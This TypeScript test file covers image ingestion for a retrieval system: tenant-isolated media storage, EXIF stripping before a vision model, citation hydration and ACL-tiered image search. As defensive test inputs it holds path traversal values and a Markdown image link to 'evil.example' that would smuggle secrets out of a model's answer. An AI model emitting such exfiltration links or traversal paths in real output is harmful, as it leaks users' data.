/**
 * Phase D unit & integration tests:
 * - LocalFileMediaAssetStore: atomic persistence, tenant isolation, delete & path traversal guard
 * - Route 1: extractDocxImages + ingestDocumentImages (EXIF stripped before VLM,
 *   structured Chunk.metadata.images, VerbatimCitationGate hydrates Citation.image_assets
 *   while still blocking raw Markdown external image exfiltration)
 * - TieredImageLibrary: hot tier 0-VLM latency, cold tier lazy VLM + cache, ACL isolation,
 *   Route 2 searchByImage cross-modal search, and federated ServiceContainer wiring
 */

import fs from "node:fs";
import os from "node:os";
import path from "node:path";

import { describe, expect, it } from "vitest";

import { RequestContext, runWithRequestContext } from "../../src/domain/context.js";
import { PromptInjectionBlockedError } from "../../src/domain/errors.js";
import { LLMResponse, QueryRequestSchema, createRetrievedEvidence } from "../../src/domain/models.js";
import type { ModelProvider, MultimodalEmbeddingProvider } from "../../src/domain/protocols.js";
import { MockEmbeddingProvider } from "../../src/gateway/mock-provider.js";
import {
  TieredImageLibrary,
  extractDocxImages,
  ingestDocumentImages,
} from "../../src/ingestion/image-ingestor.js";
import { IngestionSecurityError } from "../../src/ingestion/security.js";
import { VerbatimCitationGate } from "../../src/retrieval/citation-gate.js";
import {
  InMemoryMediaAssetStore,
  LocalFileMediaAssetStore,
} from "../../src/storage/blob/media-store.js";
import { InMemoryKnowledgeStore } from "../../src/storage/memory-store.js";
import { ServiceContainer } from "../../src/transports/container.js";
import { DEFAULT_TENANT_ID } from "../fixtures.js";

function crc32(buf: Buffer): number {
  let crc = 0xffffffff;
  for (const byte of buf) {
    crc ^= byte;
    for (let i = 0; i < 8; i += 1) {
      crc = (crc >>> 1) ^ (0xedb88320 & -(crc & 1));
    }
  }
  return (crc ^ 0xffffffff) >>> 0;
}

function buildZip(entries: Array<{ name: string; data: Buffer }>): Buffer {
  const localParts: Buffer[] = [];
  const centralParts: Buffer[] = [];
  let offset = 0;
  for (const entry of entries) {
    const nameBuf = Buffer.from(entry.name, "utf8");
    const sum = crc32(entry.data);
    const local = Buffer.alloc(30);
    local.writeUInt32LE(0x04034b50, 0);
    local.writeUInt16LE(20, 4);
    local.writeUInt32LE(sum, 14);
    local.writeUInt32LE(entry.data.length, 18);
    local.writeUInt32LE(entry.data.length, 22);
    local.writeUInt16LE(nameBuf.length, 26);
    localParts.push(local, nameBuf, entry.data);

    const central = Buffer.alloc(46);
    central.writeUInt32LE(0x02014b50, 0);
    central.writeUInt16LE(0x0314, 4);
    central.writeUInt16LE(20, 6);
    central.writeUInt32LE(sum, 16);
    central.writeUInt32LE(entry.data.length, 20);
    central.writeUInt32LE(entry.data.length, 24);
    central.writeUInt16LE(nameBuf.length, 28);
    central.writeUInt32LE((0o100644 << 16) >>> 0, 38);
    central.writeUInt32LE(offset, 42);
    centralParts.push(central, nameBuf);
    offset += local.length + nameBuf.length + entry.data.length;
  }
  const centralBuf = Buffer.concat(centralParts);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0);
  eocd.writeUInt16LE(entries.length, 8);
  eocd.writeUInt16LE(entries.length, 10);
  eocd.writeUInt32LE(centralBuf.length, 12);
  eocd.writeUInt32LE(offset, 16);
  return Buffer.concat([...localParts, centralBuf, eocd]);
}

function buildFakeJpegWithExif(secretExif: string): Buffer {
  const payload = Buffer.from(`Exif\0\0${secretExif}`, "utf8");
  const app1 = Buffer.alloc(4 + payload.length);
  app1[0] = 0xff;
  app1[1] = 0xe1;
  app1.writeUInt16BE(payload.length + 2, 2);
  payload.copy(app1, 4);
  const soi = Buffer.from([0xff, 0xd8]);
  const sos = Buffer.from([0xff, 0xda, 0x00, 0x04, 0x11, 0x22, 0xff, 0xd9]);
  return Buffer.concat([soi, app1, sos]);
}

describe("Phase D: Dual-Route Multimodal Image Ingestion & Tiered Image Library", () => {
  it("persists binary assets atomically in LocalFileMediaAssetStore and blocks path traversal", async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "meowrag-media-"));
    try {
      const store = new LocalFileMediaAssetStore(tmpDir, {
        publicBaseUrl: "https://cdn.example.com/media",
      });
      const bytes = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x01, 0x02]);
      const [uri, url] = await store.putAsset("tenant_a", "diagram_1.png", bytes, {
        mimeType: "image/png",
      });
      expect(uri).toBe("media://local/tenant_a/diagram_1.png");
      expect(url).toBe("https://cdn.example.com/media/tenant_a/diagram_1.png");

      const loaded = await store.getAsset("tenant_a", "diagram_1.png");
      expect(loaded).not.toBeNull();
      expect(loaded![0].equals(bytes)).toBe(true);
      expect(loaded![1]).toBe("image/png");

      // Cross-tenant isolation
      expect(await store.getAsset("tenant_b", "diagram_1.png")).toBeNull();

      // Path traversal blocked
      await expect(store.putAsset("../escape", "a.png", bytes)).rejects.toThrow(
        IngestionSecurityError,
      );
      await expect(store.getAsset("tenant_a", "../secret.png")).rejects.toThrow(
        IngestionSecurityError,
      );

      expect(await store.deleteAsset("tenant_a", "diagram_1.png")).toBe(true);
      expect(await store.getAsset("tenant_a", "diagram_1.png")).toBeNull();
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  it("extracts DOCX images, strips EXIF before VLM, hydrates Citation.image_assets, and still blocks Markdown exfiltration", async () => {
    const jpegWithExif = buildFakeJpegWithExif("GPS_SECRET_37.7749");
    const fakeDocx = buildZip([
      { name: "word/document.xml", data: Buffer.from("<w:document/>", "utf8") },
      { name: "word/media/wiring_step1.jpg", data: jpegWithExif },
    ]);

    const extracted = extractDocxImages(fakeDocx);
    expect(extracted.length).toBe(1);
    expect(extracted[0]!.filename).toBe("wiring_step1.jpg");

    const mediaStore = new InMemoryMediaAssetStore({ publicBaseUrl: "https://assets.local/m" });
    const kbStore = new InMemoryKnowledgeStore();
    const embedder = new MockEmbeddingProvider();
    const ctx = new RequestContext({
      tenant_id: DEFAULT_TENANT_ID,
      user_id: "u_img",
      acl_roles: ["public"],
    });

    let vlmSawExif = false;
    const res = await ingestDocumentImages({
      ctx,
      docId: "doc_wiring_manual",
      title: "Wiring Manual",
      images: extracted,
      mediaStore,
      vlmDescriber: async (imgBytes) => {
        vlmSawExif = imgBytes.toString("latin1").includes("GPS_SECRET_37.7749");
        return "接线图步骤 1：将 24V 电源接入 CTL-02 端子。";
      },
      embeddingProvider: embedder,
      docStore: kbStore,
      vectorIndex: kbStore,
    });

    expect(vlmSawExif).toBe(false);
    expect(res.images_ingested).toBe(1);
    expect(res.assets[0]!.image_url).toContain("https://assets.local/m/");

    // VerbatimCitationGate automatically attaches structured image_assets from verified chunk metadata
    const gate = new VerbatimCitationGate();
    const evidencePool = new Map([
      [res.chunks[0]!.chunk_id, createRetrievedEvidence({ chunk: res.chunks[0]!, score: 0.9 })],
    ]);
    const verified = gate.verify({
      answer: "按接线图步骤 1 将 24V 电源接入 CTL-02 端子。",
      citations: [
        {
          doc_id: "doc_wiring_manual",
          chunk_id: res.chunks[0]!.chunk_id,
          verbatim_quote: "将 24V 电源接入 CTL-02 端子",
        },
      ],
      evidencePool,
    });
    expect(verified[0]!.image_assets?.length).toBe(1);
    expect(verified[0]!.image_assets![0]!.image_url).toBe(res.assets[0]!.image_url);

    // Anti-exfiltration red line remains intact
    expect(() =>
      gate.verify({
        answer: "看图 ![leak](https://evil.example/steal?q=secret)",
        citations: [],
        evidencePool,
        requireCitations: false,
      }),
    ).toThrow(PromptInjectionBlockedError);
  });

  it("supports TieredImageLibrary hot 0-VLM, cold lazy-VLM, ACL isolation, Route 2 searchByImage, and federated container wiring", async () => {
    const mediaStore = new InMemoryMediaAssetStore({ publicBaseUrl: "https://cdn.local/img" });
    const topoPng = Buffer.from(
      "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=",
      "base64",
    );
    const alarmPng = Buffer.from(
      "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==",
      "base64",
    );
    const mockMmEmbedder: MultimodalEmbeddingProvider = {
      model_id: "mock-siglip",
      dimension: 3,
      embedText: async (texts) =>
        texts.map((t) => (t.includes("拓扑") ? [1, 0, 0] : [0, 1, 0])),
      embedImage: async (images) =>
        images.map((buf) => {
          const b = Buffer.from(buf);
          return b.equals(topoPng) || b.toString("utf8").includes("TOPO") ? [1, 0, 0] : [0, 1, 0];
        }),
    };

    const lib = new TieredImageLibrary({
      mediaStore,
      multimodalEmbedder: mockMmEmbedder,
      vlmDescriber: async (_bytes, opts) => `长尾设备排障照片：${opts.filename} 显示红色告警灯闪烁。`,
    });

    const ctxPublic = new RequestContext({
      tenant_id: DEFAULT_TENANT_ID,
      user_id: "u_pub",
      acl_roles: ["public"],
    });
    const ctxAdmin = new RequestContext({
      tenant_id: DEFAULT_TENANT_ID,
      user_id: "u_adm",
      acl_roles: ["public", "admin_only"],
    });

    await lib.registerHotImage({
      ctx: ctxPublic,
      assetId: "official_topology.png",
      data: topoPng,
      mimeType: "image/png",
      caption: "官方网关拓扑架构图：GW-03 接入 200 节点。",
      keywords: ["拓扑", "架构图", "GW-03"],
      aclRoles: ["public"],
    });
    await lib.registerLongTailImage({
      ctx: ctxAdmin,
      assetId: "field_alarm_photo.png",
      data: alarmPng,
      mimeType: "image/png",
      keywords: ["告警灯", "排障"],
      aclRoles: ["admin_only"],
    });

    // 1. Hot tier hit -> 0 live VLM calls
    const hotHits = await lib.retrieve(ctxPublic, "网关拓扑架构图");
    expect(hotHits.length).toBe(1);
    expect(hotHits[0]!.chunk.content).toContain("官方网关拓扑架构图");
    expect(lib.getLiveVlmCallCount()).toBe(0);

    // 2. ACL isolation: public user cannot see admin_only cold image
    const blockedCold = await lib.retrieve(ctxPublic, "红色告警灯");
    expect(blockedCold.length).toBe(0);
    expect(lib.getLiveVlmCallCount()).toBe(0);

    // 3. Admin user misses hot tier and triggers lazy VLM once (cached on second call)
    const coldHits1 = await lib.retrieve(ctxAdmin, "红色告警灯");
    expect(coldHits1.length).toBe(1);
    expect(coldHits1[0]!.chunk.content).toContain("红色告警灯闪烁");
    expect(lib.getLiveVlmCallCount()).toBe(1);

    await lib.retrieve(ctxAdmin, "红色告警灯");
    expect(lib.getLiveVlmCallCount()).toBe(1);

    // 4. Route 2: Image-to-Image search
    const imgHits = await lib.searchByImage(ctxPublic, Buffer.from("QUERY-TOPO"));
    expect(imgHits.length).toBe(1);
    expect(imgHits[0]!.chunk.title).toBe("official_topology.png");

    // 5. Federated wiring in ServiceContainer
    let turn = 0;
    const model: ModelProvider = {
      model_id: "mock-img-agent",
      generate: async () => {
        turn += 1;
        if (turn === 1) {
          return new LLMResponse({
            tool_calls: [{ call_id: "c1", name: "kb_search", arguments: { query: "拓扑架构图" } }],
            model_id: "mock-img-agent",
          });
        }
        return new LLMResponse({
          content: "参考官方网关拓扑架构图：GW-03 接入 200 节点。",
          citations: [
            {
              doc_id: "image_library:official_topology.png",
              chunk_id: "img:official_topology.png",
              verbatim_quote: "GW-03 接入 200 节点",
            },
          ],
          model_id: "mock-img-agent",
        });
      },
    };
    const container = await ServiceContainer.createLocalOffline({
      llm: model,
      federatedRetrievers: [lib],
    });
    const resp = await runWithRequestContext(ctxPublic, () =>
      container.harness.run(
        QueryRequestSchema.parse({ question: "请展示网关拓扑架构图说明", mode: "deep" }),
      ),
    );
    expect(resp.refused).toBe(false);
    expect(resp.citations[0]!.image_assets?.length).toBe(1);
    expect(resp.citations[0]!.image_assets![0]!.tier).toBe("hot_curated");
  });
});
